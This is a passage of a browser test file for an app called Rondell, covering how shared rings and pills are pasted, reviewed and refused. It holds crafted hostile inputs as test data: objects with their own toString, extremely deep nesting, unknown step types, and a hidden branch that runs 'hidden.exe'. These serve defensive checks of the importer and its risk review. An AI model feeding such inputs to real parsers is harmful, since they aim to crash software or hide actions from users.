  ok(ph && !/\bring\b/i.test(ph), "the placeholder doesn't say ring: " + ph);
  ok(/\bpill\b/i.test(tip) && !/\bring\b/i.test(tip), "the Text label's tip says a pill, not a ring: " + tip);
  const pillText = await p.evaluate(() => pillShareText(ringById("text").pills[0]));
  const ringsBefore = await ringCount(p);
  const inText = await p.evaluate(() => ringById("text").pills.length);
  await p.fill(".paste-in", pillText.replace(/"label": "[^"]*"/, '"label": "A single pill"'));
  await p.click(".modal-foot .btn:has-text('Add it')");
  const anyway = p.locator(".modal-foot .btn:has-text('Add anyway')");
  await p.waitForSelector("#pillName, .modal-foot .btn:has-text('Add anyway')");
  if (await anyway.count()) await anyway.click();
  await p.waitForSelector("#pillName");
  ok((await p.inputValue("#pillName")) === "A single pill", "the single pill's editor opens");
  ok((await ringCount(p)) === ringsBefore && (await p.evaluate(() => ringById("text").pills.length)) === inText + 1 && (await p.evaluate(() => ringById("text").pills.at(-1).label)) === "A single pill", "it joins the ring on the page; no ring is made");
  ok((await p.evaluate(() => ringById("text").off)) === undefined, "the ring on the page stays on");
  await p.close();

  // 15. The pinned format, as a file. Volatile between it and its round trip: only note (its keys are gone by then)
  const fixtureText = fs.readFileSync(path.join(__dirname, "fixtures", "shared-ring.json"), "utf8");
  const fixture = JSON.parse(fixtureText);
  p = await open({ settings: base() });
  await openRing(p);
  r = await read(p, fixtureText);
  ok(r && !r.error && r.ring.name === fixture.ring.name && r.subRings.length === fixture.subRings.length, "readSharedRing takes the fixture: " + J(r && r.error));
  ok(Object.keys(fixture).every((k) => TOP_KEYS.includes(k)), "its top-level keys are the pinned ones: " + Object.keys(fixture));
  ok(TOP_KEYS.every((k) => k in fixture), "and it shows them all: " + Object.keys(fixture));
  ok(Object.keys(fixture.ring).every((k) => RING_KEYS.includes(k)) && RING_KEYS.every((k) => k in fixture.ring), "the ring's keys too: " + Object.keys(fixture.ring));
  ok(fixture.subRings.every((g) => Object.keys(g).every((k) => k === "ref" || RING_KEYS.includes(k)) && typeof g.ref === "string"), "a sub ring's: the same and its ref");
  const fixPills = [...fixture.ring.pills, ...fixture.subRings.flatMap((g) => g.pills)];
  for (const k of STAYS_HERE) ok(fixPills.every((x) => !(k in x)), "no fixture pill has " + k);
  ok(Number.isInteger(fixture.ring.tap) && fixture.ring.pills[fixture.ring.tap], "tap is an index: " + fixture.ring.tap);
  ok(fixture.ring.pills.some((x) => x.steps.some((st) => st.type === "ring" && st.ring === fixture.subRings[0].ref)), "a folder pill names the sub ring's ref");
  ok(fixture.note === "Keys left out" && fixtureText.includes("{key.render}"), "it was made with a key: left out, its reference kept");
  got = await add(p, fixtureText);
  const again = JSON.parse(await textOf(p, got.ring.id));
  const { note: _note, ...stable } = fixture, { tap: _tap, ...stableRing } = fixture.ring;
  ok(same(again, { ...stable, ring: stableRing }), "a round trip of the pasted fixture equals it, apart from note and tap (a pasted ring's tap opens it):\n" + J(again) + "\n" + J(stable));
  ok(got.ring.off === true && got.subRings.length > 0 && got.subRings.every((g) => g.off === true), "its sub rings land off too");
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 16. Depth: past SHARE_DEPTH the text is refused, ring and pill; what Rondell writes fits well under it
  const DEEP = "That text nests too deep.";
  const nest = (k) => (k ? [nest(k - 1)] : 0);
  const ringAt = (k) => share({ pills: [withStep("Deep", { type: "notify", text: "x", extra: nest(k - 6) })] });   // text, ring, pills, a pill, steps, a step
  const pillAt = (k) => J({ rondellPill: 3, pill: withStep("Deep", { type: "notify", text: "x", extra: nest(k - 4) }) });   // text, pill, steps, a step
  const objectAt = (k) => (k > 1 ? { a: objectAt(k - 1) } : {});
  const twoQs = [{ id: "q1", kind: "yesno", text: "A?" }, { id: "q2", kind: "yesno", text: "B?" }];
  set = addRing(base(), { id: "ring_lanes", name: "Lanes", pills: [withStep("Three deep", { type: "if", test: "empty",
    yesSteps: [{ type: "if", test: "empty", noSteps: [{ type: "ai", model: "jev", input: "{selection}", questions: twoQs }] }] })] });
  p = await open({ settings: set });
  await openRing(p);
  const depthOf = (t) => p.evaluate((t) => shareDepth(t), t);
  ok((await p.evaluate(() => SHARE_DEPTH)) === 40, "the limit is 40");
  ok((await depthOf(ringAt(40))) === 40 && (await depthOf(ringAt(41))) === 41 && (await depthOf(pillAt(40))) === 40, "(the texts below are as deep as they say)");
  ok(!(await answer(p, ringAt(40))).error, "a ring at 40 levels is taken");
  ok((await answer(p, ringAt(41))).error === DEEP, "at 41 refused: " + J((await answer(p, ringAt(41))).error));
  ok((await answer(p, pillAt(40))).pill, "a pill at 40 levels is taken");
  ok((await answer(p, pillAt(41))).error === DEEP, "at 41 refused: " + J((await answer(p, pillAt(41))).error));
  ok((await answer(p, J({ steps: [{ type: "notify", extra: nest(39) }] }))).error === DEEP, "a bare pill too");
  ok((await answer(p, J({ rondellPill: 3, pill: { steps: [], extra: objectAt(39) } }))).error === DEEP, "objects count as lists do");
  ok((await answer(p, share({ extra: nest(39) }))).error === DEEP, "anywhere in the ring's text");
  ok((await depthOf(J({ a: '\\"' + "[{".repeat(60) }))) === 1, "brackets in a string don't count, past an escaped quote either");
  ok((await depthOf(J({ a: "\\", b: [[0]] }))) === 3, "and an escaped backslash ends no string early");
  const fitDepth = await depthOf(fixtureText);
  ok(fitDepth < 20 && !(await answer(p, fixtureText)).error, "the fixture fits well under: " + fitDepth);
  const lanesRing = await textOf(p, "ring_lanes"), lanesPill = await p.evaluate(() => pillShareText(ringById("ring_lanes").pills[0]));
  ok(JSON.parse(lanesRing).ring.pills[0].steps[0].yesSteps[0].noSteps[0].questions.length === 2, "(lanes three deep and an Ask AI with questions travel)");
  ok((await depthOf(lanesRing)) < 20 && !(await answer(p, lanesRing)).error, "that ring fits well under: " + (await depthOf(lanesRing)));
  ok((await depthOf(lanesPill)) < 20 && (await answer(p, lanesPill)).pill, "that pill too: " + (await depthOf(lanesPill)));
  await paste(p, ringAt(41));
  ok((await p.textContent(".modal .pat-hint.bad")).includes(DEEP), "the dialog says so");
  await p.click(".modal-foot .btn:has-text('Cancel')");
  await p.close();

  // 17. Active on the pasted ring wakes its sub rings at every depth; one with rules, and what's past it, stay off; Active off touches none
  const hiddenLane = (lane, steps) => withStep("Hidden way", { type: "ai", model: "jev", input: "{selection}", questions: twoQs, [lane]: steps });
  const wakeText = share({ name: "Wake", pills: [folder("Mid", "s1"), folder("Ruled", "s3"), hiddenLane("noSteps", [{ type: "ring", ring: "s5" }]), withStep("Lane way", { type: "if", test: "empty", yesSteps: [{ type: "ring", ring: "s6" }] })] }, { subRings: [
    { ref: "s1", name: "Mid", pills: [folder("Deep", "s2")] }, { ref: "s2", name: "Deep", pills: [hi("Bottom")] },
    { ref: "s3", name: "Ruled", pills: [folder("Past", "s4")] }, { ref: "s4", name: "Past", pills: [hi("x")] },
    { ref: "s5", name: "Hidden", pills: [hi("y")] }, { ref: "s6", name: "In lane", pills: [hi("z")] }] });
  p = await open({ settings: base() });
  await openRing(p);
  got = await add(p, wakeText);
  const offNow = () => p.evaluate(() => Object.fromEntries(["Wake", "Mid", "Deep", "Ruled", "Past", "Hidden", "In lane"].map((x) => [x, S.settings.rings.find((g) => g.name === x).off === true])));
  ok(same(await offNow(), { Wake: true, Mid: true, Deep: true, Ruled: true, Past: true, Hidden: true, "In lane": true }), "every ring of the text lands off: " + J(await offNow()));
  ok((await p.evaluate(() => launchMatches("ring", "Mid"))) === 0 && (await p.evaluate(() => launchMatches("pill", "Bottom"))) === 0, "no link or command reaches a sub ring or its pills yet");
  await p.evaluate((id) => { S.settings.rules.splice(catchAllAt(), 0, normRule({ when: "contains", values: ["x"], ring: id })); touch(); undoBreak(); }, got.subRings.find((g) => g.name === "Ruled").id);
  const activeSwitch = ".when-pane .wp > .switch-row:first-child .switch";
  if (!(await p.$(".when-pane"))) await p.click(".when-edit");
  await settled(p);
  const activeHelp = await p.$eval(activeSwitch, (s) => document.getElementById(s.getAttribute("aria-describedby")).textContent);
  ok(activeHelp === "When off, this ring never opens: its rules, keys and gesture are skipped and pills that open it are hidden.", "Active's help is still what it does: " + activeHelp);
  await p.click(activeSwitch);
  await settled(p);
  const AWAKE = { Wake: false, Mid: false, Deep: false, Ruled: true, Past: true, Hidden: false, "In lane": false };
  ok(same(await offNow(), AWAKE), "Active on: every depth wakes, a lane and a hidden lane too; a ring with rules and what's past it stay off: " + J(await offNow()));
  ok(!(await p.$(`#nav .nav-ring:has(.nl:text-is('Deep')) .ring-off`)) && (await p.textContent(`#nav .nav-ring:has(.nl:text-is('Ruled')) .ring-off`)) === "Off", "the nav follows");
  ok((await p.evaluate(() => launchMatches("ring", "Mid"))) === 1, "a link reaches a woken sub ring");
  await p.click(".undo-b");
  await settled(p);
  ok(same(await offNow(), { Wake: true, Mid: true, Deep: true, Ruled: true, Past: true, Hidden: true, "In lane": true }), "it's one edit: Undo puts them all back: " + J(await offNow()));
  if (!(await p.$(".when-pane"))) await p.click(".when-edit");
  await settled(p);
  await p.click(activeSwitch);
  await settled(p);
  ok(same(await offNow(), AWAKE), "and on again: " + J(await offNow()));
  await p.click(".save-bar .btn.primary");
  sv = await saved(p, (x) => x.rings.some((g) => g.name === "Deep" && g.off !== true));
  ok(sv && sv.rings.find((g) => g.name === "Past").off === true && sv.rings.find((g) => g.name === "Ruled").off === true && sv.rings.find((g) => g.name === "Wake").off !== true, "Save writes it");
  await p.click(activeSwitch);
  await settled(p);
  ok(same(await offNow(), { ...AWAKE, Wake: true }), "Active off turns off the ring only: " + J(await offNow()));
  await p.close();
  // Rings that open each other, made on this PC: the walk ends
  set = addRing(base(), { id: "ring_la", name: "Loop A", off: true, pills: [folder("To B", "ring_lb")] });
  addRing(set, { id: "ring_lb", name: "Loop B", off: true, pills: [folder("To A", "ring_la"), folder("To B", "ring_lb"), folder("To C", "ring_lc")] });
  addRing(set, { id: "ring_lc", name: "Loop C", off: true, pills: [hi("End")] });
  p = await open({ settings: set });
  ok(same(await p.evaluate(() => { const a = ringById("ring_la"); wakeSubs(a); return ["ring_la", "ring_lb", "ring_lc"].map((id) => ringById(id).off === true); }), [true, false, false]), "a loop ends with the rings past it awake, the ring it started from left alone");
  await p.close();

  // 18. The lanes an Ask AI keeps hidden count in a review: removing a question makes them live
  p = await open({ settings: base() });
  await openRing(p);
  const hiddenRun = hiddenLane("yesSteps", [{ type: "run", command: "hidden.exe" }]);
  rv = await review(p, share({ pills: [hiddenRun] }));
  ok(rv.title === "Add this ring?" && same(rv.hi, ["Runs hidden.exe"]) && same(rv.low, []), "a hidden lane's Run is a kept line of the ring's review: " + J(rv));
  rv = await review(p, share({ pills: [hiddenLane("noSteps", [{ type: "screenshot" }, { type: "ai", model: "smart", message: "x" }]), folder("In", "s1")] }, { subRings: [{ ref: "s1", name: "Sub", pills: [hiddenRun] }] }));
  ok(same(rv.hi, ["Runs hidden.exe", "Sends a screenshot to the AI"]), "what came before it in that order counts, and a sub ring's hidden lane too: " + J(rv.hi));
  const onePill = await p.evaluate((t) => riskNotes([readSharedPill(t).pill]), J({ rondellPill: 3, pill: hiddenRun }));
  ok(same(onePill, ["Hidden way: Runs hidden.exe"]), "a single pill's review counts them too, in its own line format: " + J(onePill));
  await p.close();

  // 19. Odd shapes: a step with no text type is refused at any lane depth; a type this Rondell doesn't know opens fine, so it stays
  const UNKNOWN = "That ring has an action this Rondell doesn’t know.";
  p = await open({ settings: base() });
  await openRing(p);
  const oddSteps = [["{}", [{}]], ['{"type":5}', [{ type: 5 }]], ["type null", [{ type: null }]], ["a list's type", [{ type: ["notify"] }]],
    ["{} in a lane", [{ type: "if", test: "empty", yesSteps: [{}] }]], ['{"type":5} two lanes down', [{ type: "if", test: "empty", noSteps: [{ type: "if", test: "empty", yesSteps: [{ type: 5 }] }] }]],
    ["{} in a hidden lane", [{ type: "ai", model: "jev", input: "{selection}", questions: twoQs, noSteps: [{}] }]]];
  for (const [what, steps] of oddSteps) ok((await read(p, share({ pills: [{ label: "x", steps }] }))).error === UNKNOWN, what + " is refused: " + J(await read(p, share({ pills: [{ label: "x", steps }] }))));
  const oddSub = { subRings: [{ ref: "s1", name: "A", pills: [{ label: "y", steps: [{}] }] }] };
  ok((await read(p, share({ pills: [folder("In", "s1")] }, oddSub))).error === UNKNOWN, "in a sub ring too");
  ok(!(await read(p, share({}, oddSub))).error, "a ring it can't reach isn't judged");
  r = await read(p, share({ pills: [{ label: "x", steps: [{ type: "if", test: "empty", yesSteps: [{ type: "if", test: "empty", yesSteps: [{ type: "if", test: "empty", yesSteps: [{}] }] }] }] }] }));
  ok(!r.error && !r.ring.pills[0].steps[0].yesSteps[0].yesSteps[0].yesSteps, "a lane below MAX_DEPTH is dropped, so it isn't judged: " + J(r.error));
  got = await add(p, share({ name: "Unknown", pills: [withStep("Odd", { type: "nonsense", a: 1 })] }));
  ok(got.ring.pills[0].steps[0].type === "nonsense" && got.ring.pills[0].steps[0].a === 1, "an unknown type lands, kept: " + J(got.ring.pills[0].steps[0]));
  await p.evaluate((id) => openPill(id), got.ring.pills[0].id);
  await settled(p);
  ok((await p.inputValue("#pillName")) === "Odd" && (await p.textContent(".ed-steps .step-main")) === "nonsense", "its editor opens, its card saying the type: " + (await p.textContent(".ed-steps .step-main")));
  await settingsPage.openStep(p, ".ed-steps .step-main");
  await settled(p);
  ok((await p.textContent("#edInsp .ins-head b")) === "nonsense", "and so does its inspector");
  await p.click(".ed-back");
  await settled(p);
  const ringsOdd = await ringCount(p);
  const NO_PILL = "That text has no pill or ring in it.", NOT_SHARED = "That isn’t a shared pill or ring. Copy it again with “Copy as text”.";
  await openRing(p);
  await paste(p, J({ rondellPill: 3, pill: { label: { toString: 1 }, steps: [] } }));
  ok((await p.textContent(".modal .pat-hint.bad")).includes(NOT_SHARED), "a pill whose label can't be read: the dialog says so");
  await p.click(".modal-foot .btn:has-text('Cancel')");
  await p.waitForSelector(".paste-in", { state: "detached" });
  // (a ring's text goes in New ring's dialog, a pill's in Add pill's: each a fresh one)
  for (const [bad, said] of [[share({ pills: [hi("x", { label: { toString: 1 } })] }), NOT_SHARED], [share({ pills: [withStep("x", { type: "constructor" })] }), NO_PILL], [J({ rondellPill: 3, pill: withStep("x", { type: "toString" }) }), NO_PILL]]) {
    await paste(p, bad);
    ok((await p.textContent(".modal .pat-hint.bad")).includes(said) && !!(await modal(p)), "the dialog stays open and says so: " + bad.slice(0, 80));
    await p.click(".modal-foot .btn:has-text('Cancel')");
    await p.waitForSelector(".paste-in", { state: "detached" });
  }
  ok((await ringCount(p)) === ringsOdd, "nothing is added");
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 20. At most SUB_RINGS_MAX sub rings it can reach
  const chain = (k) => Array.from({ length: k }, (_, i) => ({ ref: `s${i + 1}`, name: `Sub ${i + 1}`, pills: i + 1 < k ? [folder("Next", `s${i + 2}`)] : [hi("End")] }));
  p = await open({ settings: base() });
  await openRing(p);
  r = await read(p, share({ pills: [folder("In", "s1")] }, { subRings: chain(65) }));
  ok(r.error === "That ring has too many sub rings.", "65 are refused: " + J(r.error));
  r = await read(p, share({ pills: [folder("In", "s1")] }, { subRings: chain(64) }));
  ok(!r.error && r.subRings.length === 64 && r.subRings.every((g) => g.off === true), "64 are fine, all off: " + J(r.error));
  const fan = Array.from({ length: 65 }, (_, i) => ({ ref: `s${i + 1}`, name: `Sub ${i + 1}`, pills: [hi("x")] }));
  r = await read(p, share({ pills: [withStep("All", ...fan.map((g) => ({ type: "ring", ring: g.ref })))] }, { subRings: fan }));
  ok(r.error === "That ring has too many sub rings.", "65 from one pill too: " + J(r.error));
  r = await read(p, share({ pills: [folder("In", "s1")] }, { subRings: fan }));
  ok(!r.error && r.subRings.length === 1, "only the ones it can reach count: " + J(r.error));
  // copy refuses what paste would: 65 sub rings under the size limit
  const copied = await p.evaluate(() => {
    const top = ringById("text"), subs = Array.from({ length: 65 }, (_, i) => normRing({ id: `many${i}`, name: `Many ${i}`, pills: [] }, S.settings));
    S.settings.rings.push(...subs);
    const pill = normPill({ label: "All", steps: subs.map((g) => ({ type: "ring", ring: g.id })) });
    insertPill(top, pill);
    copyRingText(top);
    top.pills.pop();
    S.settings.rings = S.settings.rings.filter((g) => !subs.includes(g));
    return { toast: [...document.querySelectorAll(".toast")].map((x) => x.textContent) };
  });
  ok(copied.toast.includes("This ring has too many sub rings to copy as text: the limit is 64"), "65 sub rings aren't copied: " + J(copied.toast));
  // names compare as Rust's trim does: U+0085 is white space there
  ok(await p.evaluate(() => launchKey("  Notes\u0085") === "notes" && launchKey("a b") === "a b" && launchKey(null) === ""), "launchKey trims White_Space, U+0085 too");
  await p.close();

  // 21. Jev is no preset: an Ask AI's model stays jev on a pasted pill and a ring's round trip, whatever the text's models say
  const jevStep = { type: "ai", model: "jev", input: "{selection}", questions: [{ id: "q1", kind: "yesno", text: "Is it code?" }] };
  set = addRing(base(), { id: "ring_jev", name: "Checks", pills: [withStep("Check", jevStep)] });
  p = await open({ settings: set });
  await openRing(p);
  const jevPill = await p.evaluate(() => pillShareText(ringById("ring_jev").pills[0]));
  ok(same(JSON.parse(jevPill).models, []), "a shared pill lists no model for Jev: " + J(JSON.parse(jevPill).models));
  ok((await answer(p, jevPill)).pill.steps[0].model === "jev", "a pasted pill keeps jev");
  const fakeJev = [{ id: "jev", name: "Fake", provider: "anthropic", model: "claude-a" }];
  ok((await answer(p, J({ rondellPill: 3, pill: withStep("Check", jevStep), models: fakeJev }))).pill.steps[0].model === "jev", "and when the text lists a model of that id");
  text = await textOf(p, "ring_jev");
  ok(!("models" in JSON.parse(text)), "a shared ring lists none: " + J(JSON.parse(text).models));
  got = await add(p, text);
  ok(got.ring.pills[0].steps[0].model === "jev", "a ring's round trip keeps jev: " + J(got.ring.pills[0].steps[0].model));
  ok(same(got.ring.pills[0].steps[0].questions.map((q) => q.text), ["Is it code?"]), "with its question");
  r = await read(p, J({ ...JSON.parse(text), models: fakeJev }));
  ok(r.ring.pills[0].steps[0].model === "jev", "and when the text lists a model of that id");
  r = await read(p, share({ pills: [withStep("Write", { type: "ai", model: "their_b", message: "x" })] }, { models: [{ id: "their_b", name: "B", provider: "anthropic", model: "claude-b" }] }));
  ok(r.ring.pills[0].steps[0].model === "smart", "another model still maps: " + r.ring.pills[0].steps[0].model);
  await p.close();

  // 22. Key-shaped text stays here wherever it is in a pill, and in a ring's name; everything else is byte for byte
  const refPill = (label) => ({ ...withStep(label, { type: "api", method: "GET", url: "https://api.example.com/", headers: "Authorization: Bearer {key.github}" }), hint: "Uses {key.github}", showIf: { test: "contains", values: ["render"] } });
  set = addRing(base(), { id: "ring_ksub", name: "Sub " + K5, pills: [hi("In sub")] });
  addRing(set, { id: "ring_keyed", name: "Ring " + K4, pills: [
    { ...hi("Use " + K1), hint: "Try " + K2, showIf: { test: "contains", values: ["plain", K3] } },
    folder("Sub " + K5, "ring_ksub"),
  ] });
  addRing(set, { id: "ring_bare", name: K4, pills: [hi("x")] });
  addRing(set, { id: "ring_refs", name: "Refs", pills: [refPill("Open Blender")] });
  const PIC_DATA = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk";
  const picStep = () => ({ type: "ai", model: "jev", input: "{selection}", pics: { "rondel-pic-1": { format: "png", data: PIC_DATA } }, questions: [{ id: "q1", kind: "yesno", name: "Pic", text: "Is it rondel-pic-1?" }] });
  addRing(set, { id: "ring_pics", name: "Pics", pills: [withStep("Pic", { type: "if", test: "empty", yesSteps: [picStep()] }, picStep())] });
  p = await open({ settings: set });
  await openRing(p);
  const onlyKeys = [K1, K2, K3, K4, K5];
  const pillCopy = await p.evaluate(() => pillShareText(ringById("ring_keyed").pills[0]));
  for (const s of onlyKeys) ok(!pillCopy.includes(s), "a pill's text has no key in its label, hint or Show it when: " + s);
  v = JSON.parse(pillCopy);
  ok(v.note === "Keys left out", "with the note: " + J(v.note));
  ok(v.pill.label === "Use " && v.pill.hint === "Try " && same(v.pill.showIf.values, ["plain", ""]), "only the key leaves each: " + J([v.pill.label, v.pill.hint, v.pill.showIf]));
  text = await textOf(p, "ring_keyed");
  for (const s of onlyKeys) ok(!text.includes(s), "a ring's text has none, nor in its name or a sub ring's: " + s);
  v = JSON.parse(text);
  ok(v.note === "Keys left out", "with the note: " + J(v.note));
  ok(v.ring.name === "Ring " && v.subRings[0].name === "Sub ", "only the key leaves a ring's name: " + J([v.ring.name, v.subRings[0].name]));
  ok(v.ring.pills[0].label === "Use " && v.ring.pills[0].hint === "Try " && same(v.ring.pills[0].showIf.values, ["plain", ""]), "and a ring's pill's fields: " + J(v.ring.pills[0]));
  v = JSON.parse(await textOf(p, "ring_bare"));
  ok(v.ring.name === "" && v.note === "Keys left out", "a name that is only a key is empty, and the note says why: " + J([v.ring.name, v.note]));
  ok((await read(p, J(v))).ring.name === "Ring", "and it pastes as a ring with no name");
  ok(await p.evaluate(([k1, k4]) => ringById("ring_keyed").name === "Ring " + k4 && ringById("ring_keyed").pills[0].label === "Use " + k1, [K1, K4]), "copying strips the copy only");
  // {key.name} references travel, and a label with no key in it stays as it is
  const refCopy = await p.evaluate(() => pillShareText(ringById("ring_refs").pills[0]));
  v = JSON.parse(refCopy);
  ok(!("note" in v), "no key, no note: " + J(v.note));
  ok(refCopy.includes('"label": "Open Blender"') && v.pill.hint === "Uses {key.github}" && v.pill.steps[0].headers === "Authorization: Bearer {key.github}" && same(v.pill.showIf.values, ["render"]), "a reference stays and a normal label is intact: " + refCopy);
  v = JSON.parse(await textOf(p, "ring_refs"));
  ok(!("note" in v) && v.ring.name === "Refs" && v.ring.pills[0].label === "Open Blender" && v.ring.pills[0].hint === "Uses {key.github}", "as in a ring: " + J(v.ring.pills[0]));
  // a picture's base64 is full of runs that read as keys: it leaves with its step, and the note says nothing of keys
  ok((await p.evaluate(() => ringById("ring_pics").pills[0].steps[1].pics["rondel-pic-1"].data)) === PIC_DATA, "(the source really has a picture's data)");
  const picCopy = await p.evaluate(() => pillShareText(ringById("ring_pics").pills[0]));
  ok(JSON.parse(picCopy).note === "Pictures in questions aren’t copied" && !picCopy.includes(PIC_DATA), "a pill's pictures aren't called keys: " + J(JSON.parse(picCopy).note));
  text = await textOf(p, "ring_pics");
  ok(JSON.parse(text).note === "Pictures in questions aren’t copied" && !text.includes(PIC_DATA), "nor a ring's: " + J(JSON.parse(text).note));
  // no stock pill or icon reads as a key: its label, icon and hint leave as they are, with no note
  const stockOff = await p.evaluate(() => S.settings.rings.filter((g) => !["ring_keyed", "ring_ksub", "ring_bare", "ring_pics"].includes(g.id)).flatMap((g) => g.pills).filter((x) => { const c = JSON.parse(pillShareText(x)); return "note" in c || c.pill.label !== x.label || c.pill.icon !== x.icon || c.pill.hint !== x.hint; }).map((x) => x.label));
  ok(same(stockOff, []), "no stock pill is touched: " + J(stockOff));
  const iconHit = await p.evaluate(() => Object.keys(window.ICONS).filter((k) => Agent.keyShapes(k).length));
  ok(same(iconHit, []), "no library icon's name reads as a key: " + J(iconHit));
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 22b. A picked note's title (the note's first line) stays here, in a pill's text and a ring's: lanes, an Ask AI's unused
  // ones and a sub ring too; a text that has one is still read
  const NOTED = { type: "note", note: "9f2c4a7b1e3d5068", noteTitle: "Gift for Anna " + K1, what: "Tea" };
  const asksTwo = [{ id: "q1", kind: "yesno", name: "A", text: "A?" }, { id: "q2", kind: "yesno", name: "B", text: "B?" }];
  const noted = (label) => withStep(label, NOTED, { type: "if", source: "selection", test: "link", yesSteps: [NOTED], noSteps: [{ type: "ai", model: "jev", input: "{selection}", questions: asksTwo,yesSteps: [NOTED], noSteps: [NOTED] }] });
  set = addRing(base(), { id: "ring_nsub", name: "Sub notes", pills: [noted("In sub")] });
  addRing(set, { id: "ring_noted", name: "Notes", pills: [noted("In ring"), folder("Sub notes", "ring_nsub")] });
  p = await open({ settings: set });
  await openRing(p);
  await p.evaluate((x) => { S.settings.library = normLibrary({ pills: [x], rings: [] }, S.settings); }, noted("In library"));
  const notedTexts = [await textOf(p, "ring_noted"), ...await p.evaluate(() => [ringById("ring_noted").pills[0], S.settings.library.pills[0]].map(pillShareText))];
  notedTexts.forEach((t, i) => ok(!/Gift for Anna|noteTitle/.test(t) && t.split('"note": "9f2c4a7b1e3d5068"').length - 1 === (i ? 4 : 8) && !JSON.parse(t).note, `no title in ${["a ring's", "a pill's", "a library pill's"][i]} text, and no word of keys: ` + t));
  const kept = await p.evaluate(() => { duplicatePill(ringById("ring_noted").pills[0].id); return ringById("ring_noted").pills.map((x) => x.steps[0].noteTitle).filter(Boolean); });
  ok(same(kept, [NOTED.noteTitle, NOTED.noteTitle]), "the pill here and its duplicate keep it: " + J(kept));
  const titled = await p.evaluate((x) => readSharedPill(JSON.stringify({ rondellPill: 3, pill: x })).pill.steps[0].noteTitle, withStep("Old", { ...NOTED, noteTitle: "Tea list" }));
  ok(titled === "Tea list", "a text with a title is still read: " + titled);
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 23. A pasted single pill with a step the editor can't open is refused as a ring's is, at any lane depth
  const UNKNOWN_PILL = "That pill has an action this Rondell doesn’t know.";
  const alone = (steps) => J({ rondellPill: 3, pill: { label: "x", steps } });
  p = await open({ settings: base() });
  await openRing(p);
  for (const [what, steps] of oddSteps) await refuses(p, alone(steps), UNKNOWN_PILL, what);
  await refuses(p, J({ label: "x", steps: [{}] }), UNKNOWN_PILL, "a bare pill");
  for (const [what, steps] of oddSteps) await refuses(p, share({ pills: [{ label: "x", steps }] }), UNKNOWN, "as a ring: " + what);
  const deepOdd = await answer(p, alone([{ type: "if", test: "empty", yesSteps: [{ type: "if", test: "empty", yesSteps: [{ type: "if", test: "empty", yesSteps: [{}] }] }] }]));
  ok(deepOdd.pill && !deepOdd.pill.steps[0].yesSteps[0].yesSteps[0].yesSteps, "a lane below MAX_DEPTH is dropped, so it isn't judged: " + J(deepOdd.error));
  r = await answer(p, alone([{ type: "nonsense", a: 1 }]));
  ok(r.pill && r.pill.steps[0].type === "nonsense", "a type this Rondell doesn't know lands: " + J(r));
  await paste(p, alone([{ type: "nonsense", a: 1 }]));
  await p.waitForSelector("#pillName");
  ok((await p.textContent(".ed-steps .step-main")) === "nonsense", "and its editor opens");
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 24. An object with its own toString can't become text, and no spelling of it gets through; what throws in the review stays in the dialog
  p = await open({ settings: base() });
  await openRing(p);
  const unescaped = (t) => t.replace('"toString"', '"\\u0074oString"');
  for (const [what, make] of [["a ring", (steps) => share({ pills: [{ label: "x", steps }] })], ["a pill", alone]]) {
    const bad = make([{ type: "run", command: { toString: 1 } }]);
    ok(unescaped(bad) !== bad && unescaped(bad).includes("\\u0074oString"), "(the second spelling really is escaped)");
    await refuses(p, bad, NOT_SHARED, what + ", a command");
    await refuses(p, unescaped(bad), NOT_SHARED, what + ", spelled with an escape");
    await refuses(p, make([{ type: "if", test: "empty", yesSteps: [{ type: "notify", text: { toString: 1 } }] }]), NOT_SHARED, what + ", in a lane");
    await refuses(p, make(hiddenLane("noSteps", [{ type: "open", url: { toString: 1 } }]).steps), NOT_SHARED, what + ", in a hidden lane");
    await refuses(p, make([{ type: "notify", text: "x", extra: { a: [{ toString: "x" }] } }]), NOT_SHARED, what + ", in a field nothing reads");
  }
  await refuses(p, share({}, { models: [{ id: "x", toString: 1 }] }), NOT_SHARED, "beside the ring");
  // the word in a string is only a word
  const says = 'What does "toString": 1 do in JSON?';
  const asks = withStep("Asks", { type: "ai", model: "smart", message: says });
  await paste(p, share({ name: "Says", pills: [asks] }));
  await p.waitForSelector(row("Says"));
  ok((await ringNamed(p, "Says")).pills[0].steps[0].message === says, "a ring whose prompt says it pastes: " + J((await ringNamed(p, "Says")).pills[0].steps[0]));
  await paste(p, J({ rondellPill: 3, pill: asks }));
  await p.waitForSelector("#pillName");
  ok((await p.evaluate(() => curRing().pills.at(-1).steps[0].message)) === says, "so does a pill's");
  await p.click(".ed-back");
  await settled(p);
  // parsing is checked for depth first, so very deep text can't overflow; whatever else a parse throws is the same answer
  const veryDeep = "[".repeat(200000) + "]".repeat(200000);
  ok((await read(p, veryDeep)).error === DEEP && (await p.evaluate((t) => readSharedPill(t).error, veryDeep)) === DEEP, "very deep text is too deep, for either reader");
  for (const body of [share({}), J({ rondellPill: 3, pill: hi("x") })]) {
    const thrown = await p.evaluate((t) => { const real = JSON.parse; JSON.parse = () => { throw new RangeError("Maximum call stack size exceeded"); }; try { return readSharedRing(t) || readSharedPill(t); } finally { JSON.parse = real; } }, body);
    ok(thrown.error === NOT_SHARED, "a RangeError from a parse ends in the same error: " + J(thrown));
  }
  // anything that still throws while the review is worked out
  for (const [fn, text] of [["ringRiskNotes", share({})], ["riskNotes", J({ rondellPill: 3, pill: hi("x") })], ["needKeyNotes", share({})], ["needKeyNotes", J({ rondellPill: 3, pill: hi("x") })]]) {
    await p.evaluate((fn) => { window.__real = window[fn]; window[fn] = () => { throw new TypeError("no"); }; }, fn);
    await refuses(p, text, NO_PILL, fn + " throwing");
    await p.evaluate((fn) => { window[fn] = window.__real; }, fn);
  }
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 25. Hidden lanes count all the way: the models a share lists and maps, the keys a review names, an import's review
  const hiddenKey = hiddenLane("noSteps", [{ type: "api", method: "GET", url: "https://api.example.com/", headers: "Authorization: Bearer {key.hiddenkey}" }]);
  const hiddenAi = (model) => hiddenLane("yesSteps", [{ type: "ai", model, message: "x" }]);
  const foreign = [{ id: "their_b", name: "B", provider: "anthropic", model: "claude-b" }];
